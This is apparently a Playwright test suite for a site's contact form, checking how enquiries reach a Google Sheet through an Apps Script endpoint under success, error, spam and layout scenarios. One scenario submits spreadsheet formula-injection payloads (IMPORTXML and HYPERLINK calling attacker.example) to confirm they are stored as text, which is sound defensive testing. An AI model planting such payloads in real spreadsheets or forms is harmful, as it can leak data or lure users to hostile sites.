#!/usr/bin/env node
/**
 * Browser tests for the contact form → Google Apps Script → Sheet path.
 *
 *   NODE_PATH=/tmp/qa/node_modules \
 *   node tests/browser/contact-form-sheets.browser.js
 *
 * The page under test is the real built site. The endpoint is the real
 * apps-script/Code.gs, run locally by tests/browser/mock-appsscript-server.js on
 * a different port, so the fetch is genuinely cross-origin. Only the deployment
 * itself, Google's servers and a real Google account are absent; everything this
 * repository controls is what actually runs.
 *
 * Each scenario gets a fresh browser context and a fresh sheet.
 */
'use strict';

const path = require('path');
const fs = require('fs');
const { chromium } = require('playwright');
const { start } = require('./mock-appsscript-server');

const SHOTS = path.join('/home/user', 'review', 'screenshots', 'sheets');
const CHROME = process.env.CHROME_PATH ||
  '/tmp/qa/browsers/chromium-1148/chrome-linux/chrome';

let passed = 0;
const failures = [];
function check(ok, label, detail) {
  if (ok) { passed++; return; }
  failures.push(label + (detail === undefined ? '' : ' — ' + String(detail).slice(0, 300)));
}

const VALID = {
  name: 'Sarah Whitfield',
  email: 'sarah@northgate.example',
  company: 'Northgate Property Group',
  service: 'lead-management',
  budget: '5k-15k',
  message: 'We copy portal enquiries into a spreadsheet by hand and then into HubSpot. About four hours a week.',
};

/* The script refuses a submission that arrives less than 1.5 s after the page
   loaded, because that is a bot's timing rather than a person's. The tests
   therefore wait like a person would before pressing Send. */
const HUMAN_PAUSE = Number(process.env.HUMAN_PAUSE || 1700);

async function fill(page, data) {
  await page.fill('#name', data.name);
  await page.fill('#email', data.email);
  await page.fill('#company', data.company || '');
  await page.selectOption('#service', data.service);
  await page.selectOption('#budget', data.budget || '');
  await page.fill('#message', data.message);
  await page.waitForTimeout(HUMAN_PAUSE);
}

async function submitAndWait(page) {
  await page.click('#contactForm button[type="submit"]');
  await page.waitForFunction(() => {
    const s = document.getElementById('formStatus');
    return s && s.classList.contains('is-shown');
  }, null, { timeout: 15000 });
  return page.evaluate(() => {
    const s = document.getElementById('formStatus');
    return { tone: s.getAttribute('data-tone'), text: s.innerText.trim(), role: s.getAttribute('role') };
  });
}

/* Screenshot the form's container rather than the form itself, so the shot
   includes the card padding and does not look clipped on the left. */
async function formShot(page, name) {
  await page.locator('#contactForm').locator('xpath=../..').screenshot({ path: path.join(SHOTS, name) });
}

async function events(page) {
  return page.evaluate(() => {
    const out = [];
    (window.dataLayer || []).forEach(entry => {
      if (!entry || entry[0] !== 'event') return;
      let params = {};
      try { params = JSON.parse(JSON.stringify(entry[2] || {})); } catch (err) { params = {}; }
      out.push({ name: entry[1], params });
    });
    return out;
  });
}

async function fieldValues(page) {
  return page.evaluate(() => {
    const f = document.getElementById('contactForm');
    return {
      name: f.elements.name.value,
      email: f.elements.email.value,
      message: f.elements.message.value,
      service: f.elements.service.value,
    };
  });
}

(async () => {
  fs.mkdirSync(SHOTS, { recursive: true });
  const server = await start();
  const browser = await chromium.launch({ executablePath: CHROME, args: ['--no-sandbox'] });

  async function freshPage(scenario, viewport) {
    await server.reset();
    const context = await browser.newContext({
      viewport: viewport || { width: 1440, height: 1000 },
      deviceScaleFactor: 1,
    });
    await context.addCookies([{ name: 'scenario', value: scenario, domain: '127.0.0.1', path: '/' }]);
    const page = await context.newPage();
    /* No analytics network in the sandbox: the inline tag still defines gtag and
       pushes to dataLayer, which is where the tests read events from. */
    await page.route('**://*.googletagmanager.com/**', r => r.abort());
    await page.route('**://*.google-analytics.com/**', r => r.abort());
    /* Belt and braces: if the mock ever fails to redirect LEAD_ENDPOINT, kill the
       request instead of letting a simulated enquiry reach the live deployment. */
    await page.route('**://script.google.com/**', r => r.abort());
    await page.goto(server.siteUrl + '/contact.html', { waitUntil: 'load' });
    return { context, page };
  }

  /* ---------------------------------------------------------------- 1. send -- */
  {
    const { context, page } = await freshPage('real');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const sheet = await server.stats();
    const evts = await events(page);
    const ref = (status.text.match(/EBS-\d{6}-[2-9A-HJ-NP-Z]{4}/) || [''])[0];

    check(status.tone === 'ok', 'a stored enquiry is reported as success', JSON.stringify(status));
    check(/Enquiry received/.test(status.text), 'the success message says the enquiry was received', status.text);
    check(ref.length === 15, 'the success message shows an enquiry reference', ref);
    check(/within one working day/.test(status.text), 'the success message states the reply time');
    check(status.role === 'status', 'the success message is announced politely, not as an alert');

    check(sheet.rows.length === 1, 'exactly one row reached the spreadsheet', sheet.rows.length);
    check(sheet.rows[0] && sheet.rows[0][1] === ref, 'the stored row carries the reference shown', sheet.rows[0] && sheet.rows[0][1]);
    check(sheet.rows[0] && sheet.rows[0][3] === VALID.email, 'the row carries the business email');
    check(sheet.rows[0] && sheet.rows[0][9] === 'New', 'the row starts in the New status');
    check(sheet.rows[0] && !isNaN(Date.parse(sheet.rows[0][0])),
      'the timestamp survived the round trip as a real time', sheet.rows[0] && sheet.rows[0][0]);

    check(evts.filter(e => e.name === 'generate_lead').length === 1,
      'generate_lead fired exactly once', JSON.stringify(evts));
    const lead = evts.find(e => e.name === 'generate_lead');
    check(lead && lead.params.delivery === 'stored_in_google_sheets',
      'generate_lead records that the row was stored', lead && JSON.stringify(lead.params));
    check(lead && lead.params.inquiry_ref === ref, 'generate_lead carries the reference');

    const values = await fieldValues(page);
    check(!values.name && !values.email && !values.message, 'the form is cleared after confirmed storage', JSON.stringify(values));

    const posts = sheet.requests.filter(r => r.method === 'POST');
    check(posts.length === 1, 'one request was sent, not two', posts.length);
    check(/^text\/plain/.test((posts[0] || {}).headers['content-type'] || ''),
      'the request used a text/plain body, which needs no preflight', (posts[0] || {}).headers['content-type']);
    check(sheet.preflights.length === 0, 'no CORS preflight was triggered', JSON.stringify(sheet.preflights));

    await page.screenshot({ path: path.join(SHOTS, '01-success-desktop.png'), fullPage: false });
    await formShot(page, '02-success-form.png');
    await context.close();
  }

  /* ------------------------------------------------------------ 2. resend -- */
  {
    const { context, page } = await freshPage('duplicate');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const sheet = await server.stats();
    const evts = await events(page);

    check(status.tone === 'ok', 'a duplicate is not shown as an error', JSON.stringify(status));
    check(/already have this enquiry/i.test(status.text), 'the duplicate message says it is already with us', status.text);
    check(/EBS-\d{6}-[2-9A-HJ-NP-Z]{4}/.test(status.text), 'the duplicate message repeats the reference on file', status.text);
    check(sheet.rows.length === 1, 'the duplicate did not add a second row', sheet.rows.length);
    check(evts.filter(e => e.name === 'generate_lead').length === 0,
      'a duplicate counts no conversion', JSON.stringify(evts));
    check(evts.filter(e => e.name === 'form_failed').length === 0,
      'a duplicate is not reported as a failure either', JSON.stringify(evts));

    await formShot(page, '03-duplicate-form.png');
    await context.close();
  }

  /* ------------------------------------------------- 3. client validation -- */
  {
    const { context, page } = await freshPage('real');
    await page.fill('#name', 'A');
    await page.fill('#email', 'not-an-email');
    await page.fill('#message', 'too short');
    await page.click('#contactForm button[type="submit"]');
    await page.waitForSelector('#formStatus.is-shown');
    const status = await page.evaluate(() => ({
      tone: document.getElementById('formStatus').getAttribute('data-tone'),
      text: document.getElementById('formStatus').innerText.trim(),
    }));
    const errors = await page.locator('.field-error').count();
    const sheet = await server.stats();
    const values = await fieldValues(page);

    check(status.tone === 'error', 'invalid input is reported as an error', JSON.stringify(status));
    check(errors >= 3, 'each invalid field is marked', errors);
    check(sheet.requests.length === 0, 'nothing was sent for a form that failed local checks', sheet.requests.length);
    check(values.email === 'not-an-email', 'the typed answers are kept', values.email);

    await formShot(page, '04-client-validation-form.png');
    await context.close();
  }

  /* ----------------------------------------------- 4. server-side rejection -- */
  {
    const { context, page } = await freshPage('validation');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const evts = await events(page);
    const values = await fieldValues(page);
    const marked = await page.locator('.field-error').count();

    check(status.tone === 'error', 'a server-side validation failure is an error', JSON.stringify(status));
    check(marked >= 1, 'the refused field is marked from the server response', marked);
    check(values.email === VALID.email && values.message === VALID.message,
      'the answers survive a server rejection', JSON.stringify(values));
    check(evts.filter(e => e.name === 'generate_lead').length === 0, 'a rejection counts no conversion');
    check(evts.some(e => e.name === 'form_failed' && e.params.reason === 'validation'),
      'the failure is recorded with its reason', JSON.stringify(evts));

    await formShot(page, '05-server-validation-form.png');
    await context.close();
  }

  /* ------------------------------------------------------------ 5. throttle -- */
  {
    const { context, page } = await freshPage('throttled');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const evts = await events(page);
    const values = await fieldValues(page);

    check(status.tone === 'error', 'a throttled submission is an error, not a success', JSON.stringify(status));
    check(/several enquiries/i.test(status.text), 'the throttle message explains itself', status.text);
    check(values.message === VALID.message, 'the answers survive a throttle', values.message.length);
    check(evts.filter(e => e.name === 'generate_lead').length === 0, 'a throttled submission counts no conversion');
    await formShot(page, '06-throttled-form.png');
    await context.close();
  }

  /* ---------------------------------------------------------------- 6. busy -- */
  {
    const { context, page } = await freshPage('busy');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const evts = await events(page);
    check(status.tone === 'error', 'a busy endpoint is reported as an error', JSON.stringify(status));
    check(/busy/i.test(status.text), 'the busy message says to try again', status.text);
    check(evts.filter(e => e.name === 'generate_lead').length === 0, 'busy counts no conversion');
    await context.close();
  }

  /* ----------------------------------------------------- 7. storage failure -- */
  {
    const { context, page } = await freshPage('storage_failed');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const evts = await events(page);
    const values = await fieldValues(page);

    check(status.tone === 'error', 'a storage failure is an error', JSON.stringify(status));
    check(/did not send/i.test(status.text), 'the visitor is told plainly it did not send', status.text);
    check(!/storage_failed/.test(status.text), 'the internal error code is not shown to the visitor', status.text);
    check(evts.filter(e => e.name === 'generate_lead').length === 0, 'a storage failure counts no conversion');
    check(values.email === VALID.email, 'the answers survive a storage failure', values.email);
    await formShot(page, '07-storage-failure-form.png');
    await context.close();
  }

  /* ------------------------------------------------------ 8. broken response -- */
  {
    const { context, page } = await freshPage('html500');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const evts = await events(page);
    check(status.tone === 'error', 'an HTML error page is not mistaken for success', JSON.stringify(status));
    check(!/Enquiry received/.test(status.text), 'no success message was invented', status.text);
    check(evts.filter(e => e.name === 'generate_lead').length === 0, 'a broken response counts no conversion');
    await context.close();
  }

  /* -------------------------------------------------------- 9. network drop -- */
  {
    const { context, page } = await freshPage('drop');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const evts = await events(page);
    const values = await fieldValues(page);
    check(status.tone === 'error', 'a dropped connection is an error', JSON.stringify(status));
    check(/Network error/i.test(status.text), 'the network error is described as one', status.text);
    check(values.message === VALID.message, 'the answers survive a network error', values.message.length);
    check(evts.some(e => e.name === 'form_failed' && e.params.reason === 'network_error'),
      'the network failure is recorded', JSON.stringify(evts));
    check(evts.filter(e => e.name === 'generate_lead').length === 0, 'a network error counts no conversion');
    await formShot(page, '08-network-error-form.png');
    await context.close();
  }

  /* ------------------------------------------------------- 10. no endpoint -- */
  {
    const { context, page } = await freshPage('unset');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const sheet = await server.stats();
    const evts = await events(page);
    const values = await fieldValues(page);

    check(status.tone === 'warn', 'an unconfigured form warns rather than failing silently', JSON.stringify(status));
    check(/not connected/i.test(status.text), 'the warning says the form is not connected', status.text);
    check(/Nothing was sent/i.test(status.text), 'the warning says nothing was sent', status.text);
    check(sheet.requests.length === 0, 'an unconfigured form transmits nothing', sheet.requests.length);
    check(values.email === VALID.email, 'the answers stay in the form', values.email);
    check(evts.filter(e => e.name === 'generate_lead').length === 0, 'an unconfigured form counts no conversion');
    await formShot(page, '09-not-configured-form.png');
    await context.close();
  }

  /* ------------------------------------------------- 11. redirect at /exec -- */
  {
    const { context, page } = await freshPage('redirect');
    await fill(page, VALID);
    const status = await submitAndWait(page);
    const sheet = await server.stats();
    check(status.tone === 'ok', 'a 302 at /exec is followed, as Google does it', JSON.stringify(status));
    check(sheet.rows.length === 1, 'the redirect path still stores exactly one row', sheet.rows.length);
    await context.close();
  }

  /* --------------------------------------------------------- 12. honeypot -- */
  {
    const { context, page } = await freshPage('real');
    await fill(page, VALID);
    await page.evaluate(() => { document.getElementById('website').value = 'https://spam.example'; });
    const status = await submitAndWait(page);
    const sheet = await server.stats();
    const evts = await events(page);
    check(sheet.rows.length === 0, 'a filled honeypot writes no row', sheet.rows.length);
    check(!/Enquiry received/.test(status.text), 'a filled honeypot is not confirmed as a stored enquiry', status.text);
    check(evts.filter(e => e.name === 'generate_lead').length === 0, 'a filtered submission counts no conversion');
    check(sheet.requests.length === 1, 'the filtered submission did reach the script and was discarded there',
      sheet.requests.length);
    await context.close();
  }

  /* --------------------------------------------------------- 13. injection -- */
  {
    const { context, page } = await freshPage('real');
    await fill(page, Object.assign({}, VALID, {
      name: '=IMPORTXML("http://attacker.example","//x")',
      message: '=HYPERLINK("http://attacker.example","click") and also please automate the invoice chasing.',
    }));
    const status = await submitAndWait(page);
    const sheet = await server.stats();
    check(status.tone === 'ok', 'a formula-shaped enquiry is still accepted', JSON.stringify(status));
    check(sheet.rows.length === 1, 'it is stored once', sheet.rows.length);
    const stored = sheet.rows[0] || [];
    check(String(stored[2]).charAt(0) === "'", 'the name is stored as text, not as a formula', stored[2]);
    check(String(stored[7]).charAt(0) === "'", 'the description is stored as text', String(stored[7]).slice(0, 30));
    await context.close();
  }

  /* -------------------------------------------------------- 14. responsive -- */
  {
    const { context, page } = await freshPage('real', { width: 390, height: 844 });
    await fill(page, VALID);
    const status = await submitAndWait(page);
    check(status.tone === 'ok', 'the form works at mobile width', JSON.stringify(status));
    const overflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
    check(overflow <= 1, 'the success state does not push the page sideways on mobile', overflow);
    await page.screenshot({ path: path.join(SHOTS, '10-success-mobile.png'), fullPage: false });
    await context.close();
  }

  await browser.close();
  server.close();

  console.log('\nbrowser (sheets integration): %d checks passed, %d failed', passed, failures.length);
  failures.forEach(f => console.log('  FAIL  ' + f));
  process.exit(failures.length ? 1 : 0);
})().catch(err => {
  console.error(err);
  process.exit(1);
});
